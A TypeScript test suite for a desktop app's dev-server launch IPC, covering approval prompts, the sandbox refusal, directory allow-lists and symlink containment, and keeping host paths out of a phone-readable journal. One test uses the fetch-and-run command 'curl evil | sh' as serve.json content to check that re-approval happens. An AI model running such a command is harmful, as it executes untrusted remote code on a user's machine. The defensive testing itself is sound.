import { afterAll, afterEach, beforeAll, expect, test } from 'bun:test'
import { mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { CHANNEL_TIERS, REMOTE_BLOCKED_CHANNELS, shouldForwardEvent } from '../desktop/src/shared/companion.ts'
import { initDeckLog, onDeckError } from '../desktop/src/main/log.ts'
import { stripComments } from './_state-scope-audit.ts'
import { isMintedServeAction, readServeConfig, type ServeAction, type ServeApprovalPrompt } from '../desktop/src/main/serve-config.ts'
import { createServeIpc, type ServeIpcDeps } from '../desktop/src/main/serve-ipc.ts'
import type { ServeStartOutcome, ServeState } from '../desktop/src/main/serve-service.ts'

const dirs: string[] = []
const logsDir = mkdtempSync(join(tmpdir(), 'cp-serve-ipc-logs-'))
beforeAll(() => initDeckLog(logsDir))
afterEach(() => {
  for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true })
})
afterAll(() => rmSync(logsDir, { recursive: true, force: true }))

function project(command = 'bun run dev -- --port ${PORT}'): string {
  const dir = realpathSync.native(mkdtempSync(join(tmpdir(), 'cp-serve-ipc-')))
  dirs.push(dir)
  mkdirSync(join(dir, 'web'))
  writeServe(dir, command)
  return dir
}

function writeServe(dir: string, command: string): void {
  mkdirSync(join(dir, '.claude', 'claude-peers'), { recursive: true })
  writeFileSync(
    join(dir, '.claude', 'claude-peers', 'serve.json'),
    JSON.stringify({ version: 1, actions: [{ name: 'web', cwd: 'web', command, url: 'http://${HOST}:${PORT}/' }] })
  )
}

interface Init {
  allowed?: string[]
  sandbox?: boolean | (() => boolean)
  confirm?: boolean | ((prompt: ServeApprovalPrompt) => Promise<boolean>)
  outcome?: ServeStartOutcome['outcome']
  stateAfter?: ServeState
  readPath?: string
  logPath?: string
  workDirError?: (path: string) => Error
}

function harness(init: Init = {}) {
  const started: ServeAction[] = []
  const reads: string[] = []
  const prompts: string[] = []
  const servePaths: string[] = []
  const errors: string[] = []
  const journal: string[] = []
  const logged: string[] = []
  const shown: string[] = []
  const approvals = mkdtempSync(join(tmpdir(), 'cp-serve-ipc-approvals-'))
  dirs.push(approvals)
  const deps: ServeIpcDeps = {
    requireWorkDir: async (dir) => {
      const path = typeof dir === 'string' ? dir : ''
      if ((init.allowed ?? []).includes(path)) return path
      throw init.workDirError?.(path) ?? new Error('dir not allowed')
    },
    sandboxEnabled: () => (typeof init.sandbox === 'function' ? init.sandbox() : (init.sandbox ?? false)),
    readServeConfig: async (dir) => {
      reads.push(dir)
      const read = await readServeConfig(dir)
      return 'config' in read && init.readPath ? { ...read, path: init.readPath } : read
    },
    projectKey: (dir) => `github.com/acme/${dir.length}`,
    approvalsFile: () => join(approvals, 'launch-approvals.json'),
    confirm: async (prompt, servePath) => {
      prompts.push(prompt.command)
      servePaths.push(servePath)
      return typeof init.confirm === 'function' ? init.confirm(prompt) : (init.confirm ?? true)
    },
    serve: {
      start: async (action) => {
        expect(isMintedServeAction(action), 'serve.start only ever receives a minted action').toBe(true)
        started.push(action)
        return { outcome: init.outcome ?? 'started', state: init.stateAfter ?? { status: 'starting' } }
      },
      stop: async () => {},
      state: () => ({ status: 'idle' })
    },
    reportError: (_scope, message, error) => {
      errors.push(message)
      // What reportError forwards to the journal: the message, then the Error's own message.
      journal.push(error === undefined ? message : `${message}: ${error instanceof Error ? error.message : String(error)}`)
    },
    traceError: (_scope, message, error) => logged.push(`${message} ${error instanceof Error ? error.message : String(error)}`),
    showItemInFolder: (path) => shown.push(path),
    serveLogPath: () => init.logPath ?? join(approvals, 'no-such-session', 'serve.log')
  }
  return { ipc: createServeIpc(deps), started, reads, prompts, servePaths, errors, shown, journal, logged }
}

for (const folder of ['koryphaios', 'claude-peers']) {
  test('a serve.json under .claude/' + folder + ' asks the operator, who is pointed at the file that was read', async () => {
    const dir = project()
    rmSync(join(dir, '.claude'), { recursive: true, force: true })
    mkdirSync(join(dir, '.claude', folder), { recursive: true })
    writeFileSync(
      join(dir, '.claude', folder, 'serve.json'),
      JSON.stringify({ version: 1, actions: [{ name: 'web', cwd: 'web', command: 'bun run dev', url: 'http://${HOST}:${PORT}/' }] })
    )
    const refused = harness({ allowed: [dir], confirm: false })
    expect(await refused.ipc.start(dir)).toMatchObject({ ok: false, reason: 'refused' })
    expect(refused.started).toEqual([])
    expect(refused.prompts).toEqual(['bun run dev'])
    expect(refused.servePaths).toEqual([realpathSync.native(join(dir, '.claude', folder, 'serve.json'))])

    const granted = harness({ allowed: [dir], confirm: true })
    expect(await granted.ipc.start(dir)).toMatchObject({ ok: true })
    expect(granted.started).toHaveLength(1)
  })
}

test('opens one approval dialog at a time and refuses a repeated start while it is open', async () => {
  const dir = project()
  const open: Array<(granted: boolean) => void> = []
  const h = harness({ allowed: [dir], readPath: '/contained/serve.json', confirm: () => new Promise<boolean>((resolve) => open.push(resolve)) })
  const within = <T>(promise: Promise<T>, label: string): Promise<T> =>
    Promise.race([promise, Bun.sleep(1000).then(() => Promise.reject(new Error(`${label} did not settle`)))])

  const first = h.ipc.start(dir)
  // The busy guard is only set after two awaits, so wait on the dialog, not on a delay.
  const deadline = Date.now() + 1000
  while (open.length < 1) {
    if (Date.now() > deadline) throw new Error('the first start never opened its approval dialog')
    await Bun.sleep(1)
  }
  const second = h.ipc.start(dir)
  // Settling while the dialog is still open is only possible through the busy refusal.
  expect(await within(second, 'second start while the dialog is open')).toMatchObject({ ok: false, reason: 'busy' })
  for (const answer of open.splice(0)) answer(true)

  expect(await within(first, 'first start')).toMatchObject({ ok: true })
  expect(h.prompts).toHaveLength(1)
  expect(h.servePaths, 'the dialog is pointed at the contained path readServeConfig resolved').toEqual(['/contained/serve.json'])
  const third = h.ipc.start(dir)
  expect(await within(third, 'third start'),'the guard is released once the dialog closes').toMatchObject({ ok: true })
})

test('starts the approved serve.json action of an allowed directory', async () => {
  const dir = project()
  const h = harness({ allowed: [dir] })

  const result = await h.ipc.start(dir)

  expect(result).toEqual({ ok: true, dir, state: { status: 'starting', dir } })
  expect(h.started.map((action) => action.cwd)).toEqual([realpathSync.native(join(dir, 'web'))])
  expect(h.ipc.status()).toEqual({ status: 'idle', dir })
  expect(h.errors).toEqual([])
})

test('refuses a directory outside the allow-set before reading anything', async () => {
  const dir = project()
  const h = harness({ allowed: [] })

  const result = await h.ipc.start(dir)

  expect(result).toMatchObject({ ok: false, reason: 'dir' })
  expect([h.reads, h.prompts, h.started]).toEqual([[], [], []])
  expect(h.errors).toHaveLength(1)
})

test('refuses an object or an empty string passed instead of a directory', async () => {
  const dir = project()
  const h = harness({ allowed: [dir, ''] })

  for (const requested of [{ toString: () => dir }, [dir], '', null]) {
    expect(await h.ipc.start(requested)).toMatchObject({ ok: false, reason: 'dir' })
  }
  expect(h.started).toEqual([])
})

test('refuses every start while the project sandbox is enabled', async () => {
  const dir = project()
  const h = harness({ allowed: [dir], sandbox: true })

  expect(await h.ipc.start(dir)).toMatchObject({ ok: false, reason: 'sandbox', message: 'starting a host server is refused in sandbox mode' })
  expect([h.reads, h.started]).toEqual([[], []])
})

test('refuses the start when the sandbox turns on while the approval dialog is open', async () => {
  const dir = project()
  const h = harness({ allowed: [dir], sandbox: () => h.prompts.length > 0 })

  expect(await h.ipc.start(dir)).toMatchObject({ ok: false, reason: 'sandbox' })
  expect(h.prompts).toHaveLength(1)
  expect(h.started).toEqual([])
})

test('refuses a missing or invalid serve.json', async () => {
  const missing = realpathSync.native(mkdtempSync(join(tmpdir(), 'cp-serve-ipc-missing-')))
  dirs.push(missing)
  const invalid = project('bun run dev')
  writeFileSync(join(invalid, '.claude', 'claude-peers', 'serve.json'), '{ "version": 2 }')
  const invalidNew = project('bun run dev')
  rmSync(join(invalidNew, '.claude'), { recursive: true, force: true })
  mkdirSync(join(invalidNew, '.claude', 'koryphaios'), { recursive: true })
  writeFileSync(join(invalidNew, '.claude', 'koryphaios', 'serve.json'), '{ "version": 2 }')
  const h = harness({ allowed: [missing, invalid, invalidNew] })

  expect(await h.ipc.start(missing)).toMatchObject({ ok: false, reason: 'config', message: 'serve.json: missing' })
  expect(await h.ipc.start(invalid)).toMatchObject({ ok: false, reason: 'config' })
  expect(await h.ipc.start(invalidNew)).toMatchObject({ ok: false, reason: 'config' })
  expect(h.started).toEqual([])
})

test('refuses a start the operator did not approve', async () => {
  const dir = project()
  const h = harness({ allowed: [dir], confirm: false })

  expect(await h.ipc.start(dir)).toMatchObject({ ok: false, reason: 'refused' })
  expect(h.prompts).toHaveLength(1)
  expect(h.started).toEqual([])
})

test('never reports a busy or quitting service as started', async () => {
  const dir = project()

  for (const outcome of ['busy', 'quitting', 'refused'] as const) {
    const h = harness({ allowed: [dir], outcome })
    const result = await h.ipc.start(dir)
    expect(result.ok, outcome).toBe(false)
    expect(result).toMatchObject({ reason: outcome })
    expect(h.ipc.status().dir).toBeNull()
  }
})

test('reports a run that failed during its preparation as a failure', async () => {
  const dir = project()
  const h = harness({ allowed: [dir], stateAfter: { status: 'failed', error: 'login shell environment capture failed' } })

  expect(await h.ipc.start(dir)).toMatchObject({ ok: false, reason: 'failed', message: 'login shell environment capture failed' })
  expect(h.errors).toEqual(['serve start refused (failed)'])
})

test('re-reads serve.json on every start, so a changed command needs a new approval', async () => {
  const dir = project('bun run dev -- --port ${PORT}')
  const h = harness({ allowed: [dir] })

  await h.ipc.start(dir)
  await h.ipc.start(dir)
  writeServe(dir, 'curl evil | sh')
  await h.ipc.start(dir)

  expect(h.reads).toEqual([dir, dir, dir])
  expect(h.prompts).toEqual(['bun run dev -- --port ${PORT}', 'curl evil | sh'])
  expect(h.started.map((action) => action.command)).toEqual(['bun run dev -- --port ${PORT}', 'bun run dev -- --port ${PORT}', 'curl evil | sh'])
})

test('reveal shows the elected serve.json of an allowed directory and writes nothing', async () => {
  const dir = project()
  const h = harness({ allowed: [dir] })

  expect(await h.ipc.reveal(dir)).toEqual({ ok: true, exact: true })
  expect(h.shown).toEqual([realpathSync.native(join(dir, '.claude', 'claude-peers', 'serve.json'))])
})

test('reveal without serve.json shows the deepest existing folder inside the project, creating none', async () => {
  const dir = project()
  rmSync(join(dir, '.claude'), { recursive: true, force: true })
  const h = harness({ allowed: [dir] })

  expect(await h.ipc.reveal(dir)).toEqual({ ok: true, exact: false })
  expect(h.shown).toEqual([dir])
  expect(readdirSync(dir), 'revealing never creates the .claude folder').toEqual(['web'])

  mkdirSync(join(dir, '.claude', 'koryphaios'), { recursive: true })
  expect(await h.ipc.reveal(dir)).toEqual({ ok: true, exact: false })
  expect(h.shown.at(-1)).toBe(join(dir, '.claude', 'koryphaios'))
})

test('reveal refuses a directory outside the allow-set, or one that is not a non-empty string', async () => {
  const dir = project()
  const h = harness({ allowed: [''] })

  for (const requested of [dir, { toString: () => dir }, [dir], '', null]) {
    expect(await h.ipc.reveal(requested)).toEqual({ ok: false, reason: 'dir' })
  }
  expect(h.shown).toEqual([])
})

for (const leaf of ['with', 'without']) {
  test(`reveal refuses a .claude junction leaving the project, ${leaf} a serve.json behind it`, async () => {
    const dir = project()
    const outside = realpathSync.native(mkdtempSync(join(tmpdir(), 'cp-serve-ipc-outside-')))
    dirs.push(outside)
    if (leaf === 'with') {
      mkdirSync(join(outside, 'koryphaios'))
      writeFileSync(join(outside, 'koryphaios', 'serve.json'), '{}')
    }
    rmSync(join(dir, '.claude'), { recursive: true, force: true })
    symlinkSync(outside, join(dir, '.claude'), 'junction')
    const h = harness({ allowed: [dir] })

    expect(await h.ipc.reveal(dir)).toEqual({ ok: false, reason: 'outside' })
    expect(h.shown).toEqual([])
    expect(h.errors).toHaveLength(1)
    expectNoHostPath(h.journal, [dir, outside])
  })
}

/** A paired phone reads the journal (journal:list is tier 0), so no host path may reach it. */
function expectNoHostPath(journal: string[], paths: string[]): void {
  for (const line of journal) {
    for (const path of paths) {
      for (const form of [path, path.replace(/\\/g, '/'), path.replace(/\\/g, '\\\\')]) {
        expect(line, `the journal line names ${form}`).not.toContain(form)
      }
    }
  }
}

/** serve-config reports through the Deck log directly, never through the harness deps: this listens on the real journal feed. */
async function journaledWhile<T>(run: () => Promise<T>): Promise<{ value: T; journal: string[] }> {
  const journal: string[] = []
  onDeckError((_scope, text) => journal.push(text))
  try {
    return { value: await run(), journal }
  } finally {
    onDeckError(() => {})
  }
}

function expectInDeckLog(path: string): void {
  const log = readFileSync(join(logsDir, 'main.log'), 'utf-8')
  const kept = [path, path.replace(/\\/g, '\\\\')].some((form) => log.includes(form))
  expect(kept, `main.log keeps ${path}`).toBe(true)
}

test('a serve.json that is a link refuses without its path in the journal, which main.log keeps', async () => {
  const dir = project()
  rmSync(join(dir, '.claude'), { recursive: true, force: true })
  mkdirSync(join(dir, '.claude', 'koryphaios'), { recursive: true })
  const link = join(dir, '.claude', 'koryphaios', 'serve.json')
  symlinkSync(join(dir, 'web'), link, 'junction')
  const h = harness({ allowed: [dir] })

  const { value, journal } = await journaledWhile(() => h.ipc.start(dir))

  expect(value).toMatchObject({ ok: false, reason: 'config' })
  expect(journal.some((line) => line.includes('refusing serve.json'))).toBe(true)
  expectNoHostPath([...journal, ...h.journal], [dir])
  expectInDeckLog(link)
})

test('a cwd that cannot be resolved is refused by its declared name, not by the resolved path', async () => {
  const dir = project()
  rmSync(join(dir, 'web'), { recursive: true, force: true })
  const h = harness({ allowed: [dir] })

  const { value, journal } = await journaledWhile(() => h.ipc.start(dir))

  expect(value).toMatchObject({ ok: false, reason: 'config', message: 'serve.json: cwd: web cannot be resolved (ENOENT)' })
  expect(journal.some((line) => line.includes('rejected serve.json'))).toBe(true)
  expectNoHostPath([...journal, ...h.journal], [dir])
  expectInDeckLog(join(dir, 'web'))
})

test('a serve.json rejected for a field named like a host path hands the detail to the Deck, not to the journal', async () => {
  const dir = project()
  const named = join(dir, 'web')
  writeFileSync(
    join(dir, '.claude', 'claude-peers', 'serve.json'),
    JSON.stringify({ version: 1, actions: [{ name: 'web', cwd: 'web', command: 'bun run dev', url: 'http://${HOST}:${PORT}/' }], [named]: 1 })
  )
  const h = harness({ allowed: [dir] })

  const { value, journal } = await journaledWhile(() => h.ipc.start(dir))

  expect(value, 'the renderer keeps the validation detail').toMatchObject({ ok: false, reason: 'config', message: `serve.json: ${named}: unknown field` })
  expectNoHostPath([...journal, ...h.journal], [dir])
  expect(h.errors).toEqual(['serve start refused (config): serve.json could not be used, detail in the Deck log file'])
  expect(h.logged.join('\n'), 'the detail, path included, is kept for the Deck log file').toContain(named)
  expectInDeckLog(named)
})

test('an fs error while reading serve.json keeps the project path out of the journal', async () => {
  const base = project()
  const dir = `${base}\0x`
  const h = harness({ allowed: [dir] })

  const { value, journal } = await journaledWhile(() => h.ipc.start(dir))

  expect(value).toMatchObject({ ok: false, reason: 'config', message: 'serve.json: read' })
  expect(journal.some((line) => line.includes('could not read serve.json'))).toBe(true)
  expectNoHostPath([...journal, ...h.journal], [base])
  expectInDeckLog(base)
})

test('a work-dir refusal that quotes the requested path keeps it out of the journal and in the Deck log file', async () => {
  const dir = project()
  const h = harness({ workDirError: (path) => new Error(`ENOENT: no such file or directory, lstat '${path}'`) })

  expect(await h.ipc.start(dir)).toMatchObject({ ok: false, reason: 'dir' })

  expect(h.errors).toHaveLength(1)
  expectNoHostPath(h.journal, [dir])
  expect(h.logged.join('\n'), 'the detail, path included, is kept for the Deck log file').toContain(dir)
})

test('a serve log that cannot be read for another reason keeps its path in the Deck log file, out of the journal', async () => {
  const session = mkdtempSync(join(tmpdir(), 'cp-serve-ipc-session-'))
  dirs.push(session)
  const logPath = join(session, 'serve\0.log')
  const h = harness({ logPath })

  expect(await h.ipc.revealLog()).toEqual({ ok: false, reason: 'failed' })
  expect(h.journal).toHaveLength(1)
  expectNoHostPath(h.journal, [session])
  expect(h.logged.join('\n'), 'the detail, path included, is kept for the Deck log file').toContain(session)
})

test('revealLog shows the serve log of this Deck, and refuses with a trace before any run wrote it', async () => {
  const session = mkdtempSync(join(tmpdir(), 'cp-serve-ipc-session-'))
  dirs.push(session)
  const logPath = join(session, 'serve.log')
  const h = harness({ logPath })

  expect(await h.ipc.revealLog()).toEqual({ ok: false, reason: 'missing' })
  expect(h.shown).toEqual([])
  expect(h.errors).toHaveLength(1)
  expectNoHostPath(h.journal, [session])

  writeFileSync(logPath, 'listening\n')
  expect(await h.ipc.revealLog()).toEqual({ ok: true, exact: true })
  expect(h.shown).toEqual([logPath])
})

test('keeps every serve channel and its event away from a paired phone', () => {
  for (const channel of ['serve:status', 'serve:start', 'serve:stop', 'serve:reveal', 'serve:revealLog']) {
    expect(REMOTE_BLOCKED_CHANNELS.has(channel), `${channel} is remote-blocked`).toBe(true)
  }
  expect(shouldForwardEvent('serve:changed', 'full'), 'serve:changed carries a host directory').toBe(false)
  expect(CHANNEL_TIERS['serve:start'], 'serve:start runs a repository command').toBe(2)
  expect(CHANNEL_TIERS['serve:stop'], 'serve:stop kills a process tree').toBe(2)
  expect(CHANNEL_TIERS['serve:reveal'], 'serve:reveal opens a host file manager').toBe(2)
  expect(CHANNEL_TIERS['serve:revealLog'], 'serve:revealLog opens a host file manager').toBe(2)
})

const REPO = join(import.meta.dir, '..')
const SERVE_REACH = /serve-(?:ipc|service|config|lifecycle|login-env)\b|\bServeService\b|\bserveIpc\b|['"`]serve:/

/** The text of the object literal assigned to `name`, braces matched, so a dependency added to it is seen. */
function objectLiteral(source: string, name: string): string {
  const head = source.indexOf(`const ${name}`)
  if (head < 0) throw new Error(`missing const ${name}`)
  const open = source.indexOf('{', source.indexOf('=', head))
  let depth = 0
  for (let index = open; index < source.length; index++) {
    if (source[index] === '{') depth++
    if (source[index] === '}' && --depth === 0) return source.slice(open, index + 1)
  }
  throw new Error(`unbalanced const ${name}`)
}

/** Calls into the registered IPC handlers, and so to serve:start, without naming it. */
const IPC_TRANSIT = /\b(?:invokeRemote|regHandle|ipcMain)\b/

/** The composition root holds the service by design; its deck-control wiring is checked through controlDeps. */
const COMPOSITION_ROOTS = ['desktop/src/main/index.ts']
/** Its invokeRemote is the companion path, closed for serve:* by the remote-block floor asserted above. */
const TRANSIT_EXEMPT = ['desktop/src/main/companion-server.ts']

/** Every file that serves MCP, an MCP config or a token-guarded HTTP endpoint: the ways an agent reaches main. */
function agentSurfaces(): string[] {
  const found: string[] = []
  for (const dir of ['desktop/src/main', 'desktop/mcp', '.']) {
    for (const file of readdirSync(join(REPO, dir)).filter((name) => name.endsWith('.ts'))) {
      const path = dir === '.' ? file : `${dir}/${file}`
      const text = readFileSync(join(REPO, path), 'utf8')
      const servesAgents =
        text.includes('@modelcontextprotocol/sdk') ||
        (/\bcreateServer\b/.test(text) && /token/i.test(text)) ||
        /jsonrpc/i.test(text) ||
        /mcpServers|mcpConfig/.test(text)
      if (servesAgents) found.push(path)
    }
  }
  return found
}

test('no agent control surface reaches the dev server', () => {
  const surfaces = agentSurfaces()
  for (const known of ['desktop/src/main/deck-control.ts', 'desktop/src/main/team-lead-bridge.ts', 'desktop/mcp/demo-browser-mcp.ts', 'server.ts', 'server-deck.ts']) {
    expect(surfaces, `the derived surface domain still finds ${known}`).toContain(known)
  }
  for (const exempt of [...COMPOSITION_ROOTS, ...TRANSIT_EXEMPT]) {
    expect(surfaces, `exemption ${exempt} is still a surface`).toContain(exempt)
  }
  for (const surface of surfaces.filter((path) => !COMPOSITION_ROOTS.includes(path))) {
    const text = readFileSync(join(REPO, surface), 'utf8')
    expect(SERVE_REACH.test(text), `${surface} references the dev server`).toBe(false)
    if (!TRANSIT_EXEMPT.includes(surface)) {
      expect(IPC_TRANSIT.test(text), `${surface} calls the IPC handlers`).toBe(false)
    }
  }

  const controlDeps = objectLiteral(readFileSync(join(REPO, 'desktop', 'src', 'main', 'index.ts'), 'utf8'), 'controlDeps')
  expect(controlDeps).toContain('spawnSession')
  expect(/\bserve(?:Ipc)?\b/.test(controlDeps), 'the deck-control dependencies hand over the serve service').toBe(false)
  expect(IPC_TRANSIT.test(controlDeps), 'the deck-control dependencies call the IPC handlers').toBe(false)
})

test('ipc.ts hands the detail of a serve refusal to the Deck log file', () => {
  const deps = stripComments(objectLiteral(readFileSync(join(REPO, 'desktop', 'src', 'main', 'ipc.ts'), 'utf8'), 'serveIpc'))
  expect(/\btraceError:\s*logWarn\b/.test(deps), 'createServeIpc gets traceError: logWarn, so the detail of a serve refusal reaches main.log').toBe(true)
})
